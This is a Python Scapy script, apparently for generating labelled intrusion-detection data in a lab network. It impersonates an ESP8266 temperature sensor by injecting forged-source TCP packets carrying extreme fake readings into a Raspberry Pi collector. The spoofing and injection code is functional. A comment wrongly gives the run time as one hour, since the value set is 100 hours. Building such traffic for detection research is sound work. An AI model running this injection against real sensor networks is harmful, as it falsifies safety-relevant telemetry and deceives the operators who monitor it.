#!/usr/bin/env python3
"""
mitm_1_arp_intercept.py — Run on VM1 (192.168.1.150)
ROLE: MitM Simulation — intercept and delay with fake src_ip

Simulates a MitM attack by:
1. Sending modified sensor readings with a delay (simulates interception)
2. Using fake src_ip=192.168.1.201 (clean labeling)
3. Impersonating sensor 116 with manipulated values

No ARP spoofing needed — direct Scapy injection with fake src_ip.

Pi extractor records as device_201_DDMM.csv → label: MitM_ARP

Usage: sudo python3 mitm_1_arp_intercept.py
Label: MitM_ARP
"""

from scapy.all import *
import time
import struct
import random

# ── Config ────────────────────────────────────────────────────────────────────
PI_IP      = "192.168.1.215"
SENSOR_IP  = "192.168.1.116"   # sensor being impersonated
FAKE_IP    = "192.168.1.201"   # fake src_ip → device_201_DDMM.csv
IFACE      = "eth0"
INTERVAL   = 10.0              # match real ESP8266 rate (delay(10000))
DELAY      = 3.0               # simulate interception delay before resend
DURATION   = 360000              # 1 hour

# Modified values — extreme to simulate sensor manipulation
FAKE_PROFILES = [
    {"temp": 99.9,  "hum": 0.0},    # extreme heat
    {"temp": -40.0, "hum": 100.0},  # extreme cold
    {"temp": 85.0,  "hum": 5.0},    # fire simulation
    {"temp": -10.0, "hum": 98.0},   # frost simulation
]


def build_esp8266_packet(temp, hum, sport):
    """
    Build raw TCP packet matching ESP8266 binary POST.
    Simulates a packet that was intercepted from sensor 116,
    modified, and resent after DELAY seconds.
    """
    temp_int = int(temp * 100)
    hum_int  = max(0, min(65535, int(hum * 100)))
    binary_payload = struct.pack('>hH', temp_int, hum_int)

    # Match ESP8266 HTTP headers exactly
    http_request = (
        f"POST /sensor HTTP/1.1\r\n"
        f"Host: {PI_IP}:5000\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Content-Length: 4\r\n"
        f"\r\n"
    ).encode() + binary_payload

    pkt = IP(src=FAKE_IP,      # fake IP → clean label MitM_ARP
             dst=PI_IP) / \
          TCP(sport=sport,
              dport=5000,
              flags="PA",
              seq=random.randint(1000, 9999999)) / \
          Raw(load=http_request)

    return pkt


def main():
    print("=" * 60)
    print("MitM Simulation — VM1 (192.168.1.150)")
    print("=" * 60)
    print(f"Impersonating: {SENSOR_IP} (Sensor1)")
    print(f"Fake src IP:   {FAKE_IP} → device_201_DDMM.csv")
    print(f"Target Pi:     {PI_IP}:5000")
    print(f"Interval:      {INTERVAL}s (matches ESP8266)")
    print(f"Delay:         {DELAY}s (simulates interception delay)")
    print(f"Format:        ESP8266 binary (struct pack >hH)")
    print(f"Label:         MitM_ARP")
    print()

    end_time = time.time() + DURATION
    cycle    = 0

    try:
        while time.time() < end_time:
            profile = FAKE_PROFILES[cycle % len(FAKE_PROFILES)]
            temp    = profile["temp"] + random.uniform(-0.5, 0.5)
            hum     = profile["hum"]  + random.uniform(-0.5, 0.5)
            sport   = random.randint(49152, 65535)

            # Simulate interception delay
            print(f"[INTERCEPT] Holding packet for {DELAY}s...")
            time.sleep(DELAY)

            pkt = build_esp8266_packet(temp, hum, sport)
            send(pkt, iface=IFACE, verbose=False)
            cycle += 1

            print(f"[SENT] src={FAKE_IP} temp={temp:.1f}°C "
                  f"hum={hum:.1f}% (packet {cycle})")

            # Wait remaining interval
            time.sleep(INTERVAL - DELAY + random.uniform(-0.5, 0.5))

    except KeyboardInterrupt:
        print(f"\n[*] Stopped after {cycle} packets")

    print(f"[+] Done — sent {cycle} MitM packets")


if __name__ == "__main__":
    main()
